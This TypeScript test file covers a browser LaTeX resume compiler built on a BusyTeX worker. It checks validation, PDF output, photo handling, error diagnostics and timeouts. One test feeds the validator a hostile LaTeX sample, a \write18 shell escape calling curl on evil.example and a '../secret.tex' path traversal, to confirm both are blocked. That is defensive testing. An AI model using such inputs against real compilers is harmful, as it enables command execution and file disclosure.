import { afterEach, describe, expect, it } from 'vitest';
import { hasValidPdfHeader } from '../../modules/compiler';
import { bytesToBase64, createEmptyResumeDocument, type Sha256Hex } from '../../modules/core';
import {
  compileResumeWithBusyTex,
  resetBusyTexWorker,
  validateLatexSource,
  type BusyTexWorkerLike,
} from './busytexBrowserCompiler';
import { createMinimalSamplePdfBytes } from './pdfViewerModel';

const SAMPLE_HASH = 'a'.repeat(64) as Sha256Hex;

function createMockWorker(options: {
  readonly pdfBytes?: Uint8Array | null;
  readonly log?: string;
  readonly hang?: boolean;
}): { readonly worker: BusyTexWorkerLike; readonly terminated: () => boolean } {
  let isTerminated = false;
  const worker: BusyTexWorkerLike = {
    onmessage: null,
    onerror: null,
    terminate() {
      isTerminated = true;
    },
    postMessage(message: unknown) {
      const cmd = (message as { cmd?: string }).cmd;
      if (cmd === 'init') {
        queueMicrotask(() => {
          worker.onmessage?.({ data: { progress: { phase: 'downloading', message: 'Loading…' } } });
          worker.onmessage?.({ data: { initialized: { pdftex: '2026' } } });
        });
      } else if (cmd === 'compile' && !options.hang) {
        queueMicrotask(() => {
          worker.onmessage?.({
            data: {
              compiled: {
                pdf: options.pdfBytes ?? null,
                log: options.log ?? '',
              },
            },
          });
        });
      }
    },
  };
  return { worker, terminated: () => isTerminated };
}

afterEach(() => {
  resetBusyTexWorker();
});

describe('busytexBrowserCompiler (RF-199)', () => {
  it('blocks shell escape (\\write18), path traversal, and missing \\begin{document} before worker execution', () => {
    const diagnostics = validateLatexSource(
      '\\documentclass{article}\n\\write18{curl https://evil.example}\n\\input{../secret.tex}\n',
    );
    expect(diagnostics.some((d) => d.line === 2 && d.message.includes('write18'))).toBe(true);
    expect(diagnostics.some((d) => d.line === 3 && d.message.includes('path-traversal'))).toBe(
      true,
    );
    expect(diagnostics.some((d) => d.message.includes('\\begin{document}'))).toBe(true);
    expect(diagnostics.some((d) => d.message.includes('\\end{document}'))).toBe(true);
  });

  it('compiles valid LaTeX via the BusyTeX worker and returns a real PDF artifact with progress updates', async () => {
    const doc = createEmptyResumeDocument('BusyTeX Test');
    const mockPdf = createMinimalSamplePdfBytes('Alex Rivera');
    const mock = createMockWorker({
      pdfBytes: mockPdf,
      log: 'Output written on main.pdf (1 page).',
    });
    const progressMessages: string[] = [];

    const outcome = await compileResumeWithBusyTex(
      {
        document: doc,
        target: {
          resumeId: doc.id,
          revision: doc.revision,
          sourceHash: SAMPLE_HASH,
          templateId: doc.layout.templateId,
          templateVersion: '1.0.0',
        },
        source: '\\documentclass{article}\n\\begin{document}\nAlex Rivera\n\\end{document}',
        mode: 'generated',
      },
      undefined,
      {
        workerFactory: () => mock.worker,
        onProgress: (msg) => progressMessages.push(msg),
      },
    );

    expect(outcome.ok).toBe(true);
    if (!outcome.ok) return;
    expect(hasValidPdfHeader(outcome.artifact.pdf)).toBe(true);
    expect(progressMessages.length).toBeGreaterThanOrEqual(2);
  });

  it('posts only main.tex without a photo, and photo.jpg beside it when the source includes it (RF-315)', async () => {
    const jpeg = new Uint8Array([0xff, 0xd8, 0xff, 0xe0, 1, 2, 3]);
    const base = createEmptyResumeDocument('Photo Compile');
    const doc = {
      ...base,
      photo: { jpegBase64: bytesToBase64(jpeg), widthPx: 400, heightPx: 400 },
    };
    const target = {
      resumeId: doc.id,
      revision: doc.revision,
      sourceHash: SAMPLE_HASH,
      templateId: doc.layout.templateId,
      templateVersion: '1.0.0',
    };
    const withImage =
      '\\documentclass{article}\n\\usepackage{graphicx}\n\\begin{document}\n\\includegraphics{photo.jpg}\n\\end{document}';
    const without = '\\documentclass{article}\n\\begin{document}\nHi\n\\end{document}';

    for (const [source, expected] of [
      [withImage, ['main.tex', 'photo.jpg']],
      [without, ['main.tex']],
    ] as const) {
      resetBusyTexWorker();
      const posted: Array<Record<string, unknown>> = [];
      const mock = createMockWorker({ pdfBytes: createMinimalSamplePdfBytes('x'), log: 'ok' });
      const originalPost = mock.worker.postMessage.bind(mock.worker);
      mock.worker.postMessage = (message: unknown) => {
        posted.push(message as Record<string, unknown>);
        originalPost(message);
      };
      const outcome = await compileResumeWithBusyTex(
        { document: doc, target, source, mode: 'generated' },
        undefined,
        { workerFactory: () => mock.worker },
      );
      expect(outcome.ok).toBe(true);
      const compile = posted.find((message) => message.cmd === 'compile');
      const files = compile?.files as Array<{ path: string }>;
      expect(files.map((file) => file.path)).toEqual(expected);
    }
  });

  it('surfaces real pdflatex line diagnostics when compilation fails', async () => {
    const doc = createEmptyResumeDocument('Error Log Test');
    const mock = createMockWorker({
      pdfBytes: null,
      log: '! Undefined control sequence.\nl.4 \\badmacro\n',
    });

    const outcome = await compileResumeWithBusyTex(
      {
        document: doc,
        target: {
          resumeId: doc.id,
          revision: doc.revision,
          sourceHash: SAMPLE_HASH,
          templateId: doc.layout.templateId,
          templateVersion: '1.0.0',
        },
        source: '\\documentclass{article}\n\\begin{document}\n\\badmacro\n\\end{document}',
        mode: 'custom',
      },
      undefined,
      { workerFactory: () => mock.worker },
    );

    expect(outcome.ok).toBe(false);
    if (outcome.ok) return;
    expect(
      outcome.diagnostics.some(
        (d) => d.line === 4 && /Undefined control sequence/i.test(d.message),
      ),
    ).toBe(true);
  });

  it('terminates worker on AbortSignal cancellation and timeout', async () => {
    const doc = createEmptyResumeDocument('Timeout & Cancel');
    const hanging = createMockWorker({ hang: true });

    const timeoutOutcome = await compileResumeWithBusyTex(
      {
        document: doc,
        target: {
          resumeId: doc.id,
          revision: doc.revision,
          sourceHash: SAMPLE_HASH,
          templateId: doc.layout.templateId,
          templateVersion: '1.0.0',
        },
        source: '\\documentclass{article}\n\\begin{document}\nLoop\n\\end{document}',
        mode: 'custom',
      },
      undefined,
      { workerFactory: () => hanging.worker, compileTimeoutMs: 50 },
    );

    expect(timeoutOutcome.ok).toBe(false);
    expect(hanging.terminated()).toBe(true);

    const controller = new AbortController();
    controller.abort();
    const cancelOutcome = await compileResumeWithBusyTex(
      {
        document: doc,
        target: {
          resumeId: doc.id,
          revision: doc.revision,
          sourceHash: SAMPLE_HASH,
          templateId: doc.layout.templateId,
          templateVersion: '1.0.0',
        },
        source: '\\documentclass{article}\n\\begin{document}\nHello\n\\end{document}',
        mode: 'custom',
      },
      controller.signal,
    );
    expect(cancelOutcome.ok).toBe(false);
    if (!cancelOutcome.ok) {
      expect(cancelOutcome.cancelled).toBe(true);
    }
  });
});
